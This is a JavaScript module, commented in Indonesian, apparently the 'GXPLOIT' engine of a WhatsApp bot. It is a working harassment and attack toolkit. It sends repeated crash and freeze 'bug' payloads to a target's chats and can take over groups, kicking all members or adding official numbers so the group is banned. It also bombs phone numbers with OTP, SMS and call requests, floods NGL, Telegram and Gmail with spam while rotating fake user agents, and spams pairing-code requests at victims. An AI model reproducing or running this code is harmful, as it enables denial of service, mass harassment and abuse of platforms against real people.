// GXPLOIT engine — versi bot VEA.
//
// Berbeda dari repo asal (yang punya server + session sender sendiri), di sini
// SEMUA aksi memakai socket bot VEA yang sedang aktif (satu socket). Modul ini
// tidak membuka koneksi WhatsApp sendiri.
//
// Fungsi: sendbug (bug0..bug11), group (banned/kudeta1..3), sendpair, otp,
// sp4m ngl / telegram / gmail, serta status RAT.
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');

const BUG = require('./bug.cjs');
const OTP = require('./otp.cjs');
const sentlog = require('./sentlog.cjs');

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/* ─────────────────────────── capture message ids ───────────────────────────
 * bug.cjs memanggil `sock.relayMessage(jid, msg, opts)` dan `sock.sendMessage`.
 * Kita bungkus socket supaya setiap pesan yang terkirim tercatat ID-nya
 * (dipakai `.unsend <id>` untuk revoke). Untuk relayMessage tanpa `messageId`
 * kita generate sendiri dan teruskan lewat opts, jadi ID-nya pasti benar. */

let _genId = null;
function genMessageId() {
    if (!_genId) {
        try {
            const b = require('@whiskeysockets/baileys');
            _genId = typeof b.generateMessageIDV2 === 'function'
                ? () => b.generateMessageIDV2()
                : null;
        } catch { _genId = null; }
    }
    if (_genId) { try { return _genId(); } catch {} }
    return '3EB0' + crypto.randomBytes(8).toString('hex').toUpperCase();
}

/** Bungkus sock → setiap id pesan yang terkirim dikumpulkan di `captured`. */
function makeCaptureSock(sock, captured) {
    const proxy = Object.create(sock);

    proxy.relayMessage = async (jid, msg, opts = {}) => {
        const o = { ...(opts || {}) };
        if (!o.messageId) o.messageId = genMessageId();
        // Fork asal: `participant: { jid }` tanpa count = kirim ke recipient itu saja
        // + `device_fanout: 'false'`. Upstream Baileys v7 menganggapnya retry-resend
        // lalu crash di participant.count.toString() → buang participant, pertahankan
        // device_fanout agar perilaku kirimnya sama.
        if (o.participant && o.participant.jid && o.participant.count == null) {
            delete o.participant;
            o.additionalAttributes = { ...(o.additionalAttributes || {}), device_fanout: 'false' };
        }
        const res = await sock.relayMessage(jid, msg, o);
        try { captured.push({ id: o.messageId, jid }); } catch {}
        return res;
    };

    proxy.sendMessage = async (jid, content, opts = {}) => {
        const res = await sock.sendMessage(jid, content, opts);
        try {
            const id = res?.key?.id;
            if (id) captured.push({ id, jid });
        } catch {}
        return res;
    };

    return proxy;
}

/* ─────────────────────────── unsend / revoke ─────────────────────────── */

/**
 * Revoke (hapus untuk semua) pesan yang tercatat di sentlog.
 * @param {object} sock socket bot
 * @param {string} id   message id dari `.sendbug` (atau `.bugmenu`)
 * @param {string} [fallbackJid] dipakai jika entri log tidak ada
 * @returns {Promise<{ ok:boolean, error?:string, entry?:object }>}
 */
async function unsend(sock, id, fallbackJid = null) {
    const entry = sentlog.find(id);
    const targetId = entry?.id || String(id || '').trim();
    const jid = entry?.jid || fallbackJid;
    if (!targetId) return { ok: false, error: 'ID kosong' };
    if (!jid) return { ok: false, error: 'ID tidak ada di log dan tidak ada target chat' };

    try {
        const key = { remoteJid: jid, fromMe: true, id: targetId };
        if (String(jid).endsWith('@g.us')) {
            // untuk grup, participant = nomor bot sendiri
            const me = String(sock?.user?.id || '').replace(/:\d+/, '');
            if (me) key.participant = me;
        }
        await sock.sendMessage(jid, { delete: key });
        sentlog.forget(targetId);
        return { ok: true, entry: entry || { id: targetId, jid } };
    } catch (err) {
        return { ok: false, error: err.message || String(err) };
    }
}

/* ─────────────────────────── cooler ─────────────────────────── */

/**
 * Kirim 5 pesan panjang ke chat untuk mendorong virtex keluar dari layar,
 * supaya chat bisa dibuka tanpa crash.
 * @param {object} sock
 * @param {string} jid
 * @param {string} [note] teks tambahan di pesan terakhir
 * @returns {Promise<{ ok:number, fail:number }>}
 */
async function cooler(sock, jid, note = '') {
    if (!jid) return { ok: 0, fail: 0, error: 'JID kosong' };
    const filler = '—'.repeat(400);
    const line = '• '.repeat(200);
    const block = `${filler}\n${line}\n${'~'.repeat(300)}`;

    const texts = [
        `🧊 *COOLER* 1/5\n\n${block}\n\n> Pesan ini menutupi virtex di atas.`,
        `🧊 *COOLER* 2/5\n\n${block}\n\n> Silakan gulir ke bawah untuk membaca.`,
        `🧊 *COOLER* 3/5\n\n${block}\n\n> Chat aman dibuka.`,
        `🧊 *COOLER* 4/5\n\n${block}\n\n> Hampir selesai.`,
        `🧊 *COOLER* 5/5\n\n${block}\n\n> Selesai.` + (note ? `\n\n${note}` : ''),
    ];

    let ok = 0;
    let fail = 0;
    for (let i = 0; i < texts.length; i++) {
        try {
            await sock.sendMessage(jid, { text: texts[i] });
            ok++;
        } catch {
            fail++;
        }
        if (i < texts.length - 1) await sleep(400);
    }
    return { ok, fail, total: texts.length };
}

/* ─────────────────────────── bug modes ─────────────────────────── */

/** Daftar mode bug yang didukung (label → fungsi). */
const BUG_MODES = {
    bug0: { label: 'Test (text)', fn: BUG.test },
    bug1: { label: 'Freeze klik 1', fn: BUG.freeze_klik_1 },
    bug2: { label: 'Freeze klik 2', fn: BUG.freeze_klik_2 },
    bug3: { label: 'Freeze klik 3', fn: BUG.freeze_klik_3 },
    bug4: { label: 'Freeze klik 4', fn: BUG.freeze_klik_4 },
    bug5: { label: 'Lock chat 1', fn: BUG.lockChat_1 },
    bug6: { label: 'Lock chat 2', fn: BUG.lockChat_2 },
    bug7: { label: 'Freeze GC', fn: BUG.fc_gc },
    bug8: { label: 'RGB GC 1', fn: BUG.rgb_gc_1 },
    bug9: { label: 'RGB GC 2', fn: BUG.rgb_gc_2 },
    bug10: { label: 'Blank UI (virtex)', fn: BUG.blank_ui },
    bug11: { label: 'Lock chat 3 (virtex + foto)', fn: BUG.lockChat_3 },
};

const GROUP_MODES = {
    banned: 'Tambah nomor WA official ke grup',
    kudeta1: 'Kick semua member',
    kudeta2: 'Kick semua admin',
    kudeta3: 'Kick semua non-admin',
};

const OTP_MODES = { otp: 'OTP (190 endpoint)', sms: 'SMS (12 endpoint)', call: 'Call (18 endpoint)' };

/* ─────────────────────────── helpers ─────────────────────────── */

function cleanNumber(input) {
    const s = String(input || '').replace(/[^0-9]/g, '');
    if (!s) return '';
    if (s.startsWith('0')) return '62' + s.slice(1);
    if (s.startsWith('62')) return s;
    if (s.startsWith('8')) return '62' + s;
    return s;
}

function jidFor(input) {
    const s = String(input || '').trim();
    if (s.includes('@')) return s;
    const n = cleanNumber(s);
    return n ? n + '@s.whatsapp.net' : '';
}

/**
 * Resolve target menjadi JID + info grup.
 * @returns {{ jid: string, isGroup: boolean, groupId?: string, joinedVia?: string, error?: string }}
 */
async function resolveTarget(sock, target) {
    const s = String(target || '').trim();
    if (!s) return { jid: '', isGroup: false, error: 'Target kosong' };

    if (s.includes('@g.us')) return { jid: s, isGroup: true, groupId: s };
    if (s.includes('@s.whatsapp.net')) return { jid: s, isGroup: false };

    // Link undangan grup
    const link = s.match(/chat\.whatsapp\.com\/([a-zA-Z0-9_-]+)/i);
    if (link && link[1]) {
        try {
            const res = await sock.groupAcceptInvite(link[1]);
            let gid = typeof res === 'string' ? res : res?.id || res?.gid || null;
            if (gid && !gid.includes('@g.us')) gid += '@g.us';
            if (gid) return { jid: gid, isGroup: true, groupId: gid, joinedVia: gid };
            return { jid: '', isGroup: true, error: 'Gagal resolve link grup' };
        } catch (e) {
            return { jid: '', isGroup: true, error: e.message || 'Gagal join grup' };
        }
    }

    return { jid: jidFor(s), isGroup: false };
}

/* ─────────────────────────── sendbug ─────────────────────────── */

/**
 * Kirim bug ke target.
 * @param {object} sock  socket Baileys bot
 * @param {string} target nomor / jid / link grup
 * @param {string} mode  bug0..bug11
 * @param {number} amount jumlah kirim
 * @param {object} [options] opsional (mis. lockText)
 * @returns {Promise<{ ok:number, fail:number, error?:string, total:number }>}
 */
async function sendBug(sock, target, mode, amount = 1, options = {}) {
    const entry = BUG_MODES[mode];
    if (!entry) return { ok: 0, fail: 0, error: `Mode tidak dikenal: ${mode}` };

    const resolved = await resolveTarget(sock, target);
    if (resolved.error || !resolved.jid) {
        return { ok: 0, fail: 0, error: resolved.error || 'Target tidak valid' };
    }

    const total = Math.min(Math.max(parseInt(amount, 10) || 1, 1), 100);
    const jid = resolved.jid;
    let ok = 0;
    let fail = 0;
    const captured = [];

    const cap = makeCaptureSock(sock, captured);

    for (let i = 0; i < total; i++) {
        const before = captured.length;
        try {
            if (mode === 'bug5' || mode === 'bug6' || mode === 'bug11') {
                await entry.fn(cap, jid, options);
            } else {
                await entry.fn(cap, jid);
            }
            ok++;
        } catch (err) {
            fail++;
            if (fail >= 3 && ok === 0) break;
        }
        // catat ID pesan terkirim ke sentlog (untuk `.unsend`)
        for (let j = before; j < captured.length; j++) {
            sentlog.record({
                id: captured[j].id,
                jid,
                mode,
                label: entry.label,
            });
        }
        if (i < total - 1) await sleep(1500 + Math.random() * 2000);
    }

    return { ok, fail, total, isGroup: resolved.isGroup, ids: captured.map((c) => c.id) };
}

/* ─────────────────────────── group modes ─────────────────────────── */

const OFFICIAL_NUMBERS = [
    '13135550002@s.whatsapp.net',
    '15517868411@s.whatsapp.net',
    '13135550001@s.whatsapp.net',
    '13135550003@s.whatsapp.net',
    '13135550004@s.whatsapp.net',
    '13135550005@s.whatsapp.net',
    '13135550006@s.whatsapp.net',
    '13135550007@s.whatsapp.net',
    '13135550008@s.whatsapp.net',
    '13135550009@s.whatsapp.net',
    '13135550010@s.whatsapp.net',
    '13135550011@s.whatsapp.net',
    '13135550012@s.whatsapp.net',
    '13135550013@s.whatsapp.net',
    '13135550014@s.whatsapp.net',
    '13135550015@s.whatsapp.net',
];

async function groupMode(sock, target, mode) {
    if (!GROUP_MODES[mode]) return { ok: 0, fail: 0, error: `Mode tidak dikenal: ${mode}` };

    const resolved = await resolveTarget(sock, target);
    if (resolved.error || !resolved.groupId) {
        return { ok: 0, fail: 0, error: resolved.error || 'Bukan grup yang valid' };
    }
    const groupId = resolved.groupId;

    try {
        if (mode === 'banned') {
            let ok = 0;
            let fail = 0;
            for (const number of OFFICIAL_NUMBERS) {
                try {
                    await sock.groupParticipantsUpdate(groupId, [number], 'add');
                    ok++;
                } catch {
                    fail++;
                }
                await sleep(2000);
            }
            return { ok, fail, total: OFFICIAL_NUMBERS.length };
        }

        const meta = await sock.groupMetadata(groupId);
        const participants = meta.participants || [];
        const selfJid = (sock.user?.id || '').replace(/:\d+/, '');
        const selfNum = selfJid.replace(/@.*/, '');

        let toKick = [];
        if (mode === 'kudeta1') {
            toKick = participants
                .map((p) => p.id || p.jid)
                .filter((j) => j && !j.startsWith(selfNum));
        } else if (mode === 'kudeta2') {
            toKick = participants
                .filter((p) => (p.admin === 'admin' || p.admin === 'superadmin'))
                .map((p) => p.id || p.jid)
                .filter((j) => j && !j.startsWith(selfNum));
        } else if (mode === 'kudeta3') {
            toKick = participants
                .filter((p) => p.admin === null || p.admin === undefined)
                .map((p) => p.id || p.jid)
                .filter((j) => j && !j.startsWith(selfNum));
        }

        if (!toKick.length) return { ok: 0, fail: 0, total: 0, error: 'Tidak ada target untuk di-kick' };

        await sock.groupParticipantsUpdate(groupId, toKick, 'remove');
        return { ok: toKick.length, fail: 0, total: toKick.length };
    } catch (err) {
        return { ok: 0, fail: 0, error: err.message || String(err) };
    }
}

/* ─────────────────────────── OTP ─────────────────────────── */

async function sendOtp(username, target, mode = 'otp') {
    const clean = cleanNumber(target);
    if (!clean || clean.length < 8) return { ok: false, error: 'Nomor tidak valid' };
    const type = OTP_MODES[mode] ? mode : 'otp';
    try {
        const res = await OTP(username, clean, type);
        return { ok: true, ...res };
    } catch (err) {
        return { ok: false, error: err.message || String(err) };
    }
}

/* ─────────────────────────── sp4m ngl ─────────────────────────── */

async function sp4mNgl(target, question, amount = 1, delay = 0) {
    const cleanTarget = String(target || '').trim().replace(/^@/, '');
    const cleanQuestion = String(question || '').trim();
    if (cleanTarget.length < 3 || cleanTarget.length > 30) return { ok: 0, fail: 0, error: 'Username NGL tidak valid (3-30)' };
    if (!cleanQuestion || cleanQuestion.length > 500) return { ok: 0, fail: 0, error: 'Question 1-500 karakter' };

    const total = Math.min(Math.max(parseInt(amount, 10) || 1, 1), 100);
    const userAgents = [
        'Mozilla/5.0 (Linux; Android 14; SM-S921B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36',
        'Mozilla/5.0 (Linux; Android 13; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36',
        'Mozilla/5.0 (iPhone; CPU iPhone OS 17_3_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    ];

    let ok = 0;
    let fail = 0;

    for (let i = 0; i < total; i++) {
        try {
            const res = await fetch('https://ngl.link/api/submit', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                    'User-Agent': userAgents[i % userAgents.length],
                    Accept: 'application/json',
                    Origin: 'https://ngl.link',
                    Referer: 'https://ngl.link/',
                },
                body: JSON.stringify({
                    username: cleanTarget,
                    question: cleanQuestion,
                    deviceId: crypto.randomUUID ? crypto.randomUUID() : `${Date.now()}-${Math.random()}`,
                    gameSlug: '',
                    referrer: 'https://l.instagram.com/',
                }),
            });
            const raw = await res.text();
            let data = null;
            try { data = JSON.parse(raw); } catch { data = { error: raw.trim() }; }
            if (res.ok && data?.questionId) ok++;
            else {
                fail++;
                if (res.status === 429 || res.status === 404 || res.status === 400) break;
            }
        } catch {
            fail++;
        }
        if (i < total - 1) await sleep(delay > 0 ? Math.min(delay, 5000) : 500);
    }

    return { ok, fail, total };
}

/* ─────────────────────────── sp4m telegram ─────────────────────────── */

async function sp4mTelegram(botToken, chatId, message, amount = 1, delay = 0) {
    const token = String(botToken || '').trim();
    const chat = String(chatId || '').trim();
    const msg = String(message || '').trim();
    if (token.length < 10) return { ok: 0, fail: 0, error: 'Bot token tidak valid' };
    if (!chat) return { ok: 0, fail: 0, error: 'Chat ID kosong' };
    if (!msg) return { ok: 0, fail: 0, error: 'Pesan kosong' };

    const total = Math.min(Math.max(parseInt(amount, 10) || 1, 1), 100);
    const url = `https://api.telegram.org/bot${token}/sendMessage`;
    let ok = 0;
    let fail = 0;

    for (let i = 0; i < total; i++) {
        try {
            const res = await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: chat, text: msg }),
            });
            const raw = await res.text();
            let data = null;
            try { data = JSON.parse(raw); } catch { data = { ok: false }; }
            if (res.ok && data.ok) ok++;
            else {
                fail++;
                if (res.status === 429 || data?.error_code === 401 || data?.error_code === 400) break;
            }
        } catch {
            fail++;
        }
        if (i < total - 1) await sleep(delay > 0 ? Math.min(delay, 5000) : 500);
    }

    return { ok, fail, total };
}

/* ─────────────────────────── sp4m gmail ─────────────────────────── */

async function sp4mGmail(targetEmail, subject, message, delay = 0) {
    const email = String(targetEmail || '').trim();
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) return { ok: 0, fail: 0, error: 'Email tidak valid' };
    if (!subject || !message) return { ok: 0, fail: 0, error: 'Subject/pesan kosong' };

    let accounts = [];
    try {
        const raw = fs.readFileSync(path.join(__dirname, 'gmail.json'), 'utf8');
        const parsed = JSON.parse(raw);
        accounts = (Array.isArray(parsed) ? parsed : [])
            .map((a) => ({ username: (a.username || '').trim(), password: (a.password || '').replace(/\s+/g, '') }))
            .filter((a) => a.username && a.password);
    } catch (err) {
        return { ok: 0, fail: 0, error: 'Gagal baca gmail.json: ' + err.message };
    }
    if (!accounts.length) return { ok: 0, fail: 0, error: 'Tidak ada akun gmail' };

    let nodemailer;
    try { nodemailer = require('nodemailer'); } catch { return { ok: 0, fail: 0, error: 'nodemailer tidak terpasang' }; }

    let ok = 0;
    let fail = 0;
    for (let i = 0; i < accounts.length; i++) {
        const acc = accounts[i];
        try {
            const transporter = nodemailer.createTransport({
                service: 'gmail',
                auth: { user: acc.username, pass: acc.password },
                connectionTimeout: 5000,
                greetingTimeout: 3000,
                socketTimeout: 5000,
            });
            await transporter.sendMail({
                from: `"${Math.random().toString(36).substring(2, 10)}" <${acc.username}>`,
                to: email,
                subject,
                text: message,
            });
            ok++;
        } catch {
            fail++;
        }
        if (i < accounts.length - 1) await sleep(delay > 0 ? Math.min(delay, 5000) : 1000);
    }
    return { ok, fail, total: accounts.length };
}

/* ─────────────────────────── sendpair ─────────────────────────── */

async function sendPair(target, amount = 1) {
    const clean = cleanNumber(target);
    if (!clean || clean.length < 8) return { ok: 0, fail: 0, error: 'Nomor tidak valid' };
    const total = Math.min(Math.max(parseInt(amount, 10) || 1, 1), 5);

    let baileys;
    try { baileys = require('@whiskeysockets/baileys'); } catch (e) { return { ok: 0, fail: 0, error: 'baileys tidak tersedia' }; }
    const { default: makeWASocket, useMultiFileAuthState, fetchLatestBaileysVersion } = baileys;
    const pino = require('pino');

    const AUTH_DIR = path.join(path.resolve(__dirname, '..', '..'), 'storage', 'GXPLOIT', 'pair-auth');
    fs.mkdirSync(AUTH_DIR, { recursive: true });

    let ok = 0;
    let fail = 0;
    const codes = [];

    for (let i = 0; i < total; i++) {
        const authPath = path.join(AUTH_DIR, `temp_pairing_${Date.now()}_${i}`);
        try {
            const { state, saveCreds } = await useMultiFileAuthState(authPath);
            const { version } = await fetchLatestBaileysVersion();
            const sock = makeWASocket({
                auth: state,
                version: version || [2, 3000, 1043857760],
                printQRInTerminal: false,
                syncFullHistory: false,
                logger: pino({ level: 'silent' }),
                browser: ['Ubuntu', 'Chrome', '20.0.04'],
                connectTimeoutMs: 15000,
                defaultQueryTimeoutMs: 0,
            });
            sock.ev.on('creds.update', saveCreds);
            await sleep(2500);
            const code = await sock.requestPairingCode(clean);
            if (code) {
                codes.push(code.match(/.{1,4}/g)?.join('-') || code);
                ok++;
            } else fail++;
            try { await sock.logout(); } catch {}
        } catch {
            fail++;
        }
        try { fs.rmSync(authPath, { recursive: true, force: true }); } catch {}
        if (i < total - 1) await sleep(1500 + Math.random() * 3000);
    }

    return { ok, fail, total, codes };
}

module.exports = {
    BUG_MODES,
    GROUP_MODES,
    OTP_MODES,
    cleanNumber,
    jidFor,
    resolveTarget,
    sendBug,
    unsend,
    cooler,
    sentlog,
    groupMode,
    sendOtp,
    sp4mNgl,
    sp4mTelegram,
    sp4mGmail,
    sendPair,
    sleep,
};
